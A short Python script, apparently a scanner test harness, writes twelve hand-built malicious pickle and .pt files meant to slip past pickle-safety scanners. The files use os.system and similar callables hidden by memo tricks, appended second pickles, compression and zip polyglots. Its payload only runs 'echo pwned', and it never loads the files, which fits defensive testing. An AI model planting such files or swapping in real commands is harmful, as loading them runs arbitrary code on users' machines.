"""Write the bypass corpus to a directory (argv[1]). Builds bytes only; never loads them."""
import bz2, io, pickle, struct, sys, zipfile
from pathlib import Path

out = Path(sys.argv[1]); out.mkdir(parents=True, exist_ok=True)
EVIL = b"\x80\x02cposix\nsystem\nX\x0a\x00\x00\x00echo pwned\x85R."
su = lambda s: b"\x8c" + bytes([len(s.encode())]) + s.encode()
call = lambda m, n: b"\x80\x02c" + f"{m}\n{n}\n".encode() + b"X\x01\x00\x00\x00x\x85R."

files = {
    "01_timeit.pkl": call("timeit", "timeit"),
    "02_pydoc_pipepager.pkl": call("pydoc", "pipepager"),
    "03_cProfile_run.pkl": call("cProfile", "run"),
    "04_posixsubprocess.pkl": call("_posixsubprocess", "fork_exec"),
    "05_memo_drift.pkl": b"\x80\x04}\x940" + su("os") + b"\x94" + su("system") + b"\x9400h\x01h\x02\x93" + su("echo pwned") + b"\x85R.",
    "06_inst_protocol0.pkl": b"(S'echo pwned'\nios\nsystem\n.",
    "07_second_pickle.pt": pickle.dumps(1, protocol=2) + EVIL,
    "08_bz2.pkl": bz2.compress(EVIL),
    "09_raw.dat": EVIL,
}
for k, v in files.items():
    (out / k).write_bytes(v)
buf = io.BytesIO()
with zipfile.ZipFile(buf, "w") as zf:
    zf.writestr("archive/data.pkl", pickle.dumps([1, 2], protocol=2))
(out / "10_polyglot.pt").write_bytes(EVIL + buf.getvalue())
with zipfile.ZipFile(out / "11_zip_member_no_suffix.pt", "w") as zf:
    zf.writestr("archive/data", EVIL)
(out / "12_unparseable_prefix.pkl").write_bytes(b"\x80\x02\xff" + EVIL)
